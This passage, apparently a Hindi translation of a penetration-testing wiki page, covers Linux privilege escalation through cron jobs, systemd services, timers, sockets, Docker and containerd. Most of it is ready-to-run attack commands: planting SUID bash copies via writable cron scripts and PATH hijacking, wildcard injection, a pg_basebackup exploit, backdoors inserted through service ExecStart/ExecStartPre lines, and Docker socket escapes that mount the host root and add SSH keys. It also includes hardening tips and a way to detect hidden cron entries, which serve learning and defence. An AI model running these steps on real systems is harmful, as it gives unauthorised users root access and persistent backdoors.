/tmp/rootshell -p   # root shell
```

सुरक्षा सुदृढ़ीकरण
- Crontab UI को रूट के रूप में न चलाएँ; समर्पित उपयोगकर्ता और न्यूनतम अनुमतियों का उपयोग करें
- लोकलहोस्ट से बाँधें और फ़ायरवॉल/VPN के ज़रिए पहुँच को भी सीमित करें; पासवर्ड दोबारा इस्तेमाल न करें
- यूनिट फ़ाइलों में सीक्रेट एम्बेड न करें; सीक्रेट स्टोर या केवल-रूट के लिए उपलब्ध EnvironmentFile का उपयोग करें
- माँग पर चलाए गए जॉब के लिए ऑडिट/लॉगिंग सक्षम करें

जाँचें कि कोई निर्धारित जॉब असुरक्षित तो नहीं है। शायद आप रूट द्वारा चलाई जाने वाली स्क्रिप्ट का फ़ायदा उठा सकें (वाइल्डकार्ड की कमज़ोरी? क्या आप उन फ़ाइलों में बदलाव कर सकते हैं जिनका उपयोग रूट करता है? सिमलिंक का उपयोग करें? उस डायरेक्टरी में खास फ़ाइलें बनाएँ जिसका उपयोग रूट करता है?)

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

अगर `run-parts` का उपयोग किया जाता है, तो जाँचें कि कौन-से नाम वास्तव में चलेंगे:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

इससे गलत सकारात्मक नतीजे नहीं मिलेंगे। लिखने योग्य आवधिक डायरेक्टरी तभी उपयोगी है, जब आपके पेलोड का फ़ाइलनाम स्थानीय `run-parts` नियमों से मेल खाता हो।

### <span class="translation-source-anchor" id="cron-path"></span>Cron पथ

उदाहरण के लिए, _/etc/crontab_ के अंदर आपको PATH मिल सकता है: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_ध्यान दें कि "user" उपयोगकर्ता को /home/user पर लिखने की अनुमति है_)

यदि इस crontab में root उपयोगकर्ता पाथ सेट किए बिना कोई कमांड या स्क्रिप्ट चलाने की कोशिश करता है। उदाहरण के लिए: _\* \* \* \* root overwrite.sh_\
तो, आप इसका उपयोग करके root शेल प्राप्त कर सकते हैं:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>वाइल्डकार्ड का उपयोग करने वाली स्क्रिप्ट के साथ Cron (वाइल्डकार्ड इंजेक्शन)

यदि root द्वारा चलाई जाने वाली किसी स्क्रिप्ट में कमांड के भीतर “**\***” है, तो आप इसका फायदा उठाकर अप्रत्याशित काम (जैसे privesc) कर सकते हैं। उदाहरण:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**यदि वाइल्डकार्ड से पहले कोई पाथ हो, जैसे** _**/some/path/\***_ **, तो यह असुरक्षित नहीं है (यहाँ तक कि** _**./\***_ **भी नहीं)।**

वाइल्डकार्ड के शोषण की अन्य तरकीबों के लिए यह पेज पढ़ें:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Cron लॉग पार्सर में Bash अंकगणितीय विस्तार इंजेक्शन

Bash अंकगणित अविश्वसनीय टेक्स्ट को एक व्यंजक के रूप में समझ सकता है। प्रभावित Bash संदर्भों में, उस व्यंजक के भीतर ऐरे सबस्क्रिप्ट कमांड सब्स्टिट्यूशन का मूल्यांकन कर सकता है। यदि कोई विशेषाधिकार-प्राप्त cron/parser हमलावर-नियंत्रित लॉग टेक्स्ट को ऐसी अंकगणितीय तुलना में रखता है, तो सब्स्टिट्यूशन parser की पहचान के साथ चल सकता है।<sup>[[22]](#references)</sup> यह सटीक Bash व्यंजक और संस्करण पर निर्भर करता है; विस्तारित वेरिएबल में मौजूद अकेली `$(...)0` स्ट्रिंग अपने आप में पुनर्मूल्यांकन का विश्वसनीय प्रदर्शन नहीं है।

इनपुट फ़ाइल मेटाडेटा या उपयोगकर्ता-लिखने योग्य स्थान से पढ़े गए किसी अन्य फ़ील्ड से भी आ सकता है। उदाहरण के लिए, एक विशेषाधिकार-प्राप्त क्लीनअप स्क्रिप्ट जो किसी इमेज का `Producer` टैग पढ़ती है और उसकी तुलना `[[ "$producer" -eq "expected" ]]` से करती है, अंकगणितीय तुलना करती है, भले ही वेरिएबल उद्धरण-चिह्नों में हो। अनुसूचित पहचान, टैग प्रदान कर सकने वाली फ़ाइलें, तुलना से पहले होने वाले रूपांतरण और Bash का सटीक व्यवहार पता करें। टेक्स्ट लेबल के लिए स्ट्रिंग तुलना का उपयोग करें; संख्याओं के लिए, अंकगणित से पहले इनपुट को दशमलव अंकों के रूप में मान्य करें। [Bash के अंकगणितीय नियम](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html) देखें।

- आम असुरक्षित पैटर्न:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- ऐरे-सबस्क्रिप्ट तंत्र की सुरक्षित स्थानीय व्यवहार-जाँच (कोई विशेषाधिकार-प्राप्त प्रक्रिया या फ़ाइल परिवर्तन नहीं):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

वास्तविक अनुसूचित स्क्रिप्ट और उसके द्वारा खोले जाने वाले शाब्दिक इनपुट पाथ का पता लगाएँ। भले ही लॉग फ़ाइल स्वयं लिखने योग्य न हो, लेकिन जो उपयोगकर्ता उसके नॉन-स्टिकी पैरेंट में लिख और वहाँ तक जा सकता है, वह उसकी डायरेक्टरी एंट्री बदलने में सक्षम हो सकता है; `namei -l` इन अनुमतियों में अंतर समझने में मदद करता है। कोई अलग लिखने योग्य लॉग पाथ, अपठनीय शेड्यूलर, या ऐसा पार्सर जो उस फ़ील्ड का Bash अंकगणित के रूप में कभी मूल्यांकन नहीं करता, इस रास्ते की पुष्टि नहीं करता।

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Cron स्क्रिप्ट ओवरराइटिंग और सिमलिंक

यदि आप **रूट द्वारा निष्पादित क्रॉन स्क्रिप्ट को संशोधित कर सकते हैं** , तो आप बहुत आसानी से शेल प्राप्त कर सकते हैं:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

यदि रूट द्वारा निष्पादित स्क्रिप्ट ऐसी **डायरेक्टरी का उपयोग करती है जिस पर आपका पूरा नियंत्रण है**, तो शायद उस फ़ोल्डर को हटाकर **उसकी जगह किसी दूसरे फ़ोल्डर का सिमलिंक बना देना** उपयोगी हो सकता है, जहाँ आपकी नियंत्रित स्क्रिप्ट मौजूद हो।

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>सिमलिंक का सत्यापन और अधिक सुरक्षित फ़ाइल प्रबंधन

विशेषाधिकार-प्राप्त स्क्रिप्ट/बाइनरी की समीक्षा करते समय, जो पथ के ज़रिए फ़ाइलें पढ़ती या लिखती हैं, जाँचें कि लिंक कैसे संभाले जाते हैं:

- `stat()` सिमलिंक को फ़ॉलो करता है और लक्ष्य का मेटाडेटा लौटाता है।
- `lstat()` स्वयं लिंक का मेटाडेटा लौटाता है।
- `readlink -f` और `namei -l` अंतिम लक्ष्य का पता लगाने और पथ के प्रत्येक घटक की अनुमतियाँ दिखाने में मदद करते हैं।

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

डिफ़ेंडर/डेवलपर सिमलिंक से जुड़ी चालों से बचने के लिए ये अधिक सुरक्षित तरीके अपना सकते हैं:

- `O_EXCL` को `O_CREAT` के साथ इस्तेमाल करें: यदि पथ पहले से मौजूद हो तो विफल हो जाएँ (इससे हमलावर द्वारा पहले से बनाए गए लिंक/फ़ाइलें रुक जाती हैं)।
- `openat()`: किसी विश्वसनीय डायरेक्टरी के फ़ाइल डिस्क्रिप्टर के सापेक्ष काम करें।
- `mkstemp()`: सुरक्षित अनुमतियों के साथ अस्थायी फ़ाइलें परमाण्विक रूप से बनाएँ।

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>लिखने योग्य पेलोड वाले कस्टम-हस्ताक्षरित क्रॉन बाइनरी
एक सामान्य उपयोगकर्ता, जो रूट क्रॉन जॉब द्वारा चलाए जाने वाले सटीक बाइनरी में लिख सकता है, विशेषाधिकार सीमा पार कर सकता है; लेकिन कस्टम हस्ताक्षर जाँच बिना हस्ताक्षर वाले प्रतिस्थापन को अस्वीकार कर सकती है। दस्तावेज़ीकृत मामले में, रूट के स्वामित्व वाला ELF मोड `0760` पर था, जिससे उसके समूह का सदस्य उसमें लिख सकता था, जबकि रूट स्वामी उसे निष्पादित कर सकता था। दिखाई देने वाले प्रक्रिया ट्रेस में दिखा कि जॉब द्वारा बाइनरी चलाने से पहले `objcopy` ने `.text_sig` निकाला; पूरा सत्यापनकर्ता स्क्रिप्ट पढ़ने योग्य नहीं था।<sup>[[2]](#references)</sup>

सफल प्रतिस्थापन पर ELF साइनर का उपयोग करके लीक हुई निजी हस्ताक्षर सामग्री से हस्ताक्षर किए गए थे। इसके [प्रारूप के दस्तावेज़](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) में निष्पादन योग्य फ़ाइल के `.text` से प्राप्त हस्ताक्षर अनुभाग का वर्णन है। सिर्फ़ `.text_sig` में प्रमाणपत्र या मेल खाती हुई स्ट्रिंग जोड़ने से यह साबित नहीं होता कि अनदेखा सत्यापनकर्ता उसे स्वीकार करेगा। यह निष्कर्ष निकालने से पहले कि लिखने योग्य हस्ताक्षरित बाइनरी का दुरुपयोग किया जा सकता है, वास्तविक निर्धारित पथ, प्रभावी लेखन पहुँच, रूट द्वारा निष्पादन और सत्यापनकर्ता की नीति की जाँच करें। अकेला `.text_sig` अनुभाग केवल समीक्षा के लिए एक संकेत है।

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>बार-बार चलने वाले क्रॉन जॉब

आप हर 1, 2 या 5 मिनट में निष्पादित होने वाली प्रक्रियाओं को खोजने के लिए प्रक्रियाओं की निगरानी कर सकते हैं। शायद आप इसका लाभ उठाकर विशेषाधिकार बढ़ा सकें।

उदाहरण के लिए, **1 मिनट तक हर 0.1 सेकंड पर निगरानी करने**, **कम बार निष्पादित कमांडों को पहले क्रमबद्ध करने** और सबसे अधिक निष्पादित कमांडों को हटाने के लिए, आप यह कर सकते हैं:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**आप इसका भी उपयोग कर सकते हैं** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (यह शुरू होने वाली हर प्रक्रिया की निगरानी करेगा और उसे सूचीबद्ध करेगा)।

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>हमलावर द्वारा सेट किए गए मोड बिट्स को सुरक्षित रखने वाले रूट बैकअप (pg_basebackup)

यदि रूट के स्वामित्व वाला कोई क्रॉन, आपके द्वारा लिखे जा सकने वाले डेटाबेस डायरेक्टरी पर `pg_basebackup` (या कोई भी रिकर्सिव कॉपी) चलाता है, तो आप एक **SUID/SGID बाइनरी** रख सकते हैं, जिसे बैकअप आउटपुट में उन्हीं मोड बिट्स के साथ **root:root** के रूप में दोबारा कॉपी किया जाएगा।<sup>[[26]](#references)</sup>

खोज की सामान्य प्रक्रिया (कम विशेषाधिकार वाले DB उपयोगकर्ता के रूप में):
- हर मिनट कुछ ऐसा चलाने वाले रूट क्रॉन का पता लगाने के लिए `pspy` का उपयोग करें`/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/`।
- पुष्टि करें कि स्रोत क्लस्टर (जैसे, `/var/lib/postgresql/14/main`) आपके लिए लिखने योग्य है और जॉब के बाद गंतव्य (`/opt/backups/current`) का स्वामित्व रूट के पास हो जाता है।

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

यह इसलिए काम करता है क्योंकि `pg_basebackup` क्लस्टर की कॉपी करते समय फ़ाइल मोड बिट्स को सुरक्षित रखता है; रूट द्वारा चलाए जाने पर, गंतव्य फ़ाइलों को **रूट का स्वामित्व + हमलावर द्वारा चुने गए SUID/SGID** मिल जाते हैं। अनुमतियाँ सुरक्षित रखने और किसी निष्पादन योग्य स्थान पर लिखने वाली ऐसी ही कोई भी विशेषाधिकार-प्राप्त बैकअप/कॉपी प्रक्रिया असुरक्षित है।

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>अदृश्य क्रॉन जॉब

किसी टिप्पणी के बाद **कैरिज रिटर्न डालकर** (न्यूलाइन कैरेक्टर के बिना) क्रॉन जॉब बनाना संभव है, और क्रॉन जॉब काम करेगा। उदाहरण (कैरिज रिटर्न कैरेक्टर पर ध्यान दें):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

इस तरह की गुप्त प्रविष्टि का पता लगाने के लिए, ऐसे टूल से क्रॉन फ़ाइलों की जाँच करें जो कंट्रोल कैरेक्टर दिखाते हैं:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>सर्विस

### <span class="translation-source-anchor" id="writable-service-files"></span>लिखने योग्य _.service_ फ़ाइलें

जाँचें कि क्या आप किसी `.service` फ़ाइल में लिख सकते हैं; यदि हाँ, तो आप उसे **संशोधित कर सकते हैं** ताकि वह **चलाए** आपका **बैकडोर तब** जब सेवा **शुरू हो**, सेवा **दोबारा शुरू** होने पर या **बंद** होने पर (शायद आपको मशीन के रीबूट होने तक इंतज़ार करना पड़े)।\
उदाहरण के लिए, .service फ़ाइल में **`ExecStart=/tmp/script.sh`** के साथ अपना बैकडोर बनाएँ।

### <span class="translation-source-anchor" id="writable-service-binaries"></span>लिखने योग्य सेवा बाइनरी

ध्यान रखें कि यदि आपके पास **सेवाओं द्वारा निष्पादित की जाने वाली बाइनरी पर लिखने की अनुमति** है, तो आप उन्हें बैकडोर से बदल सकते हैं, ताकि सेवा दोबारा निष्पादित होने पर बैकडोर चलें।

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd PATH - रिलेटिव पाथ

आप **systemd** द्वारा उपयोग किया जाने वाला PATH यहाँ देख सकते हैं:

```bash
systemctl show-environment
```

यदि आप पाते हैं कि PATH के किसी फ़ोल्डर में **लिख** सकते हैं, तो आप **विशेषाधिकार बढ़ा** सकते हैं। आपको सेवा कॉन्फ़िगरेशन फ़ाइलों में उपयोग किए गए **रिलेटिव पाथ** खोजने चाहिए, जैसे:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

फिर, जिस systemd PATH फ़ोल्डर में आप लिख सकते हैं, उसके अंदर **निष्पादन योग्य** फ़ाइल बनाएँ, जिसका नाम **रिलेटिव पाथ बाइनरी के समान हो** , और जब सेवा से असुरक्षित कार्रवाई (**शुरू**, **बंद**, **रीलोड**) निष्पादित करने को कहा जाए, तो आपका **बैकडोर चलाया जाएगा** (कम विशेषाधिकार वाले उपयोगकर्ता आमतौर पर सेवाएँ शुरू/बंद नहीं कर सकते, लेकिन जाँचें कि क्या आप `sudo -l` का उपयोग कर सकते हैं)।

**`man systemd.service` में सेवाओं के बारे में और जानें।**

## <span class="translation-source-anchor" id="timers"></span>**टाइमर**

**टाइमर** systemd यूनिट फ़ाइलें हैं, जिनके नाम का अंत `**.timer**` से होता है और जो `**.service**` फ़ाइलों या घटनाओं को नियंत्रित करती हैं। **टाइमर** को क्रॉन के विकल्प के रूप में इस्तेमाल किया जा सकता है, क्योंकि इनमें कैलेंडर समय और मोनोटोनिक समय की घटनाओं के लिए अंतर्निहित समर्थन होता है और इन्हें एसिंक्रोनस रूप से चलाया जा सकता है।

आप सभी टाइमर की सूची इस तरह देख सकते हैं:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>लिखने योग्य टाइमर

अगर आप किसी टाइमर को संशोधित कर सकते हैं, तो आप उससे systemd.unit की कुछ इकाइयाँ (जैसे `.service` या `.target`) निष्पादित करवा सकते हैं।

```bash
Unit=backdoor.service
```

दस्तावेज़ में आप पढ़ सकते हैं कि Unit क्या है:

> यह टाइमर समाप्त होने पर सक्रिय की जाने वाली इकाई है। आर्ग्युमेंट एक इकाई का नाम है, जिसका प्रत्यय ".timer" नहीं होता। अगर यह निर्दिष्ट नहीं है, तो इसका डिफ़ॉल्ट मान ऐसी सेवा होता है जिसका नाम प्रत्यय को छोड़कर टाइमर इकाई के नाम के समान हो। (ऊपर देखें।) यह अनुशंसित है कि सक्रिय की जाने वाली इकाई और टाइमर इकाई का नाम प्रत्यय को छोड़कर एक जैसा हो।

इसलिए, इस अनुमति का दुरुपयोग करने के लिए आपको यह करना होगा:

- ऐसी कोई systemd इकाई (जैसे `.service`) ढूँढ़ें जो **लिखने योग्य बाइनरी निष्पादित करती हो**
- ऐसी कोई systemd इकाई ढूँढ़ें जो **सापेक्ष पथ निष्पादित करती हो** और जिसके **लिखने योग्य विशेषाधिकार** आपके पास **systemd PATH** पर हों (उस निष्पादन योग्य की नकल करने के लिए)।

**`man systemd.timer` से टाइमर के बारे में और जानें।**

### <span class="translation-source-anchor" id="enabling-timer"></span>**टाइमर सक्षम करना**

टाइमर सक्षम करने के लिए आपको रूट विशेषाधिकारों की आवश्यकता है और यह निष्पादित करना होगा:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

ध्यान दें, **टाइमर** को `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer` पर इसकी सिमलिंक बनाकर **सक्रिय** किया जाता है।

## <span class="translation-source-anchor" id="sockets"></span>सॉकेट

यूनिक्स डोमेन सॉकेट (UDS) क्लाइंट-सर्वर मॉडल के भीतर एक ही या अलग-अलग मशीनों पर **प्रक्रियाओं के बीच संचार** को सक्षम करते हैं। ये कंप्यूटरों के बीच संचार के लिए मानक यूनिक्स डिस्क्रिप्टर फ़ाइलों का उपयोग करते हैं और इन्हें `.socket` फ़ाइलों के माध्यम से सेट अप किया जाता है।<sup>[[14]](#references)</sup>

सॉकेट को `.socket` फ़ाइलों का उपयोग करके कॉन्फ़िगर किया जा सकता है।

**`man systemd.socket` से सॉकेट के बारे में और जानें।** इस फ़ाइल में कई दिलचस्प पैरामीटर कॉन्फ़िगर किए जा सकते हैं:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: ये विकल्प अलग-अलग हैं, लेकिन इनका सारांश यह **बताता है कि सॉकेट कहाँ सुनने वाला है** (AF_UNIX सॉकेट फ़ाइल का पथ, सुनने के लिए IPv4/6 और/या पोर्ट नंबर आदि)।
- `Accept`: यह एक बूलियन आर्ग्युमेंट लेता है। अगर **true** है, तो हर आने वाले कनेक्शन के लिए **एक सेवा इंस्टेंस शुरू किया जाता है** और उसे केवल कनेक्शन सॉकेट दिया जाता है। अगर **false** है, तो सभी सुनने वाले सॉकेट स्वयं **शुरू की गई सेवा इकाई को दिए जाते हैं**, और सभी कनेक्शनों के लिए केवल एक सेवा इकाई शुरू की जाती है। डेटाग्राम सॉकेट और FIFO के लिए इस मान को अनदेखा किया जाता है, जहाँ एक ही सेवा इकाई बिना किसी शर्त के आने वाले सभी ट्रैफ़िक को संभालती है। **डिफ़ॉल्ट मान false है**. प्रदर्शन संबंधी कारणों से, यह अनुशंसित है कि नए डेमन केवल ऐसे तरीके से लिखे जाएँ जो `Accept=no` के अनुकूल हो।
- `ExecStartPre`, `ExecStartPost`: ये एक या अधिक कमांड लाइन लेते हैं, जिन्हें सुनने वाले **सॉकेट**/FIFO **बनाए** और बाइंड किए जाने से क्रमशः **पहले** या **बाद में** निष्पादित किया जाता है। कमांड लाइन का पहला टोकन एक पूर्ण फ़ाइलनाम होना चाहिए, जिसके बाद प्रक्रिया के आर्ग्युमेंट होने चाहिए।
- `ExecStopPre`, `ExecStopPost`: अतिरिक्त **कमांड** जिन्हें **पहले निष्पादित** या **बाद में** सुनने वाले **सॉकेट**/FIFOs को क्रमशः **बंद** और हटाने से पहले या बाद में निष्पादित किए जाते हैं।
- `Service`: आने वाले **ट्रैफ़िक** पर सक्रिय **करने के लिए** **सेवा** यूनिट का नाम निर्दिष्ट करता है। यह सेटिंग केवल Accept=no वाले सॉकेट के लिए अनुमत है। इसका डिफ़ॉल्ट मान उसी नाम वाली सेवा है जो सॉकेट के नाम से मेल खाती है (केवल प्रत्यय बदला हुआ होता है)। अधिकांश मामलों में, इस विकल्प का उपयोग करना आवश्यक नहीं होना चाहिए।

### <span class="translation-source-anchor" id="writable-socket-files"></span>लिखने योग्य .socket फ़ाइलें

यदि आपको कोई **लिखने योग्य** `.socket` फ़ाइल मिलती है, तो आप `[Socket]` अनुभाग की शुरुआत में कुछ ऐसा **जोड़** सकते हैं: `ExecStartPre=/home/kali/sys/backdoor`, और सॉकेट बनने से पहले बैकडोर निष्पादित हो जाएगा। इसलिए, आपको **संभवतः मशीन के रीबूट होने तक प्रतीक्षा करनी होगी।**\
_ध्यान दें कि सिस्टम में उस सॉकेट फ़ाइल कॉन्फ़िगरेशन का उपयोग होना चाहिए, अन्यथा बैकडोर निष्पादित नहीं होगा_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>सॉकेट सक्रियण + लिखने योग्य यूनिट पथ (गुम सेवा बनाएं)

एक और गंभीर गलत कॉन्फ़िगरेशन है:

- `Accept=no` वाली सॉकेट यूनिट और `Service=<name>.service`
- संदर्भित सेवा यूनिट मौजूद नहीं है
- हमलावर `/etc/systemd/system` (या किसी अन्य यूनिट खोज पथ) में लिख सकता है

उस स्थिति में, हमलावर `<name>.service` बना सकता है, फिर सॉकेट पर ट्रैफ़िक भेज सकता है ताकि systemd नई सेवा को लोड करे और root के रूप में निष्पादित करे।

त्वरित प्रक्रिया:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>लिखने योग्य सॉकेट

यदि आप **कोई लिखने योग्य सॉकेट पहचानते हैं** (_यहाँ हम Unix सॉकेट की बात कर रहे हैं, कॉन्फ़िगरेशन वाली `.socket` फ़ाइलों की नहीं_), तो **आप उस सॉकेट से संचार** कर सकते हैं और शायद किसी भेद्यता का शोषण कर सकते हैं।

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Unix सॉकेट की गणना करें

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>रॉ कनेक्शन

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**शोषण का उदाहरण:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>HTTP सॉकेट

ध्यान दें कि HTTP अनुरोधों को सुनने वाले कुछ **सॉकेट** हो सकते हैं (_मेरा मतलब .socket फ़ाइलों से नहीं, बल्कि Unix सॉकेट के रूप में काम करने वाली फ़ाइलों से है_)। आप इसे इस तरह जाँच सकते हैं:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

यदि सॉकेट **HTTP अनुरोध का जवाब देता है** , तो आप इससे **संचार** कर सकते हैं और शायद किसी **भेद्यता का शोषण** कर सकते हैं।

### <span class="translation-source-anchor" id="writable-docker-socket"></span>लिखने योग्य Docker सॉकेट

Docker सॉकेट, जो अक्सर `/var/run/docker.sock` पर मिलता है, एक महत्वपूर्ण फ़ाइल है जिसे सुरक्षित रखा जाना चाहिए। डिफ़ॉल्ट रूप से, इसे `root` उपयोगकर्ता और `docker` समूह के सदस्य लिख सकते हैं। इस सॉकेट पर लिखने की पहुँच होने से विशेषाधिकार बढ़ सकते हैं। यहाँ बताया गया है कि यह कैसे किया जा सकता है और Docker CLI उपलब्ध न होने पर कौन-से वैकल्पिक तरीके अपनाए जा सकते हैं।

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Docker CLI से विशेषाधिकार बढ़ाना**

यदि आपके पास Docker सॉकेट पर लिखने की पहुँच है, तो आप निम्न कमांड का उपयोग करके विशेषाधिकार बढ़ा सकते हैं:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

ये कमांड आपको होस्ट के फ़ाइल सिस्टम तक रूट-स्तर की पहुँच वाला कंटेनर चलाने देते हैं।

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**सीधे Docker API का उपयोग करना**

ऐसी स्थिति में जब Docker CLI उपलब्ध न हो, तब भी Unix सॉकेट पर सीधे HTTP का उपयोग करके Docker सॉकेट का दुरुपयोग किया जा सकता है। सबसे भरोसेमंद तरीका यह है:

- होस्ट रूट को बाइंड-माउंट करके लंबे समय तक चलने वाला हेल्पर कंटेनर बनाएँ
- उसे शुरू करें
- उस हेल्पर के अंदर एक `exec` इंस्टेंस बनाएँ
- `exec` इंस्टेंस शुरू करें और API के ज़रिए उसका आउटपुट पढ़ें

**Docker इमेज की सूची बनाएँ**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**हेल्पर कंटेनर बनाएँ और शुरू करें**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**एक exec इंस्टेंस बनाएँ**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**exec इंस्टेंस शुरू करें और आउटपुट पढ़ें**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

यह तरीका आमतौर पर `socat` या `nc -U` के साथ `attach` को मैन्युअल रूप से चलाने की कोशिश से ज़्यादा भरोसेमंद होता है। `/:/host` के साथ हेल्पर बनाने के बाद, आप `exec` के अतिरिक्त इंस्टेंस का उपयोग करके `/host/root/...` जैसी फ़ाइलें पढ़ सकते हैं, `/host/root/.ssh` के तहत SSH कुंजियाँ जोड़ सकते हैं या होस्ट की स्टार्टअप फ़ाइलों में बदलाव कर सकते हैं।

### <span class="translation-source-anchor" id="others"></span>अन्य

ध्यान दें कि यदि आपके पास Docker सॉकेट पर लिखने की अनुमति इसलिए है क्योंकि आप **`docker` समूह के सदस्य हैं** , तो आपके पास [**विशेषाधिकार बढ़ाने के और भी तरीके**](../../user-information/interesting-groups-linux-pe/index.html#docker-group) हैं। यदि [**Docker API किसी पोर्ट पर सुन रहा है** , तो आप उससे भी छेड़छाड़ कर सकते हैं](../../../network-services-pentesting/2375-pentesting-docker.md#compromising)।

कंटेनरों से बाहर निकलने या विशेषाधिकार बढ़ाने के लिए कंटेनर रनटाइम का दुरुपयोग करने के **और तरीके** यहाँ देखें:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd (ctr) के ज़रिए विशेषाधिकार बढ़ाना

यदि आपको पता चलता है कि आप **`ctr`** कमांड का उपयोग कर सकते हैं, तो अगला पृष्ठ पढ़ें, क्योंकि **विशेषाधिकार बढ़ाने के लिए आप इसका दुरुपयोग कर सकते हैं**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

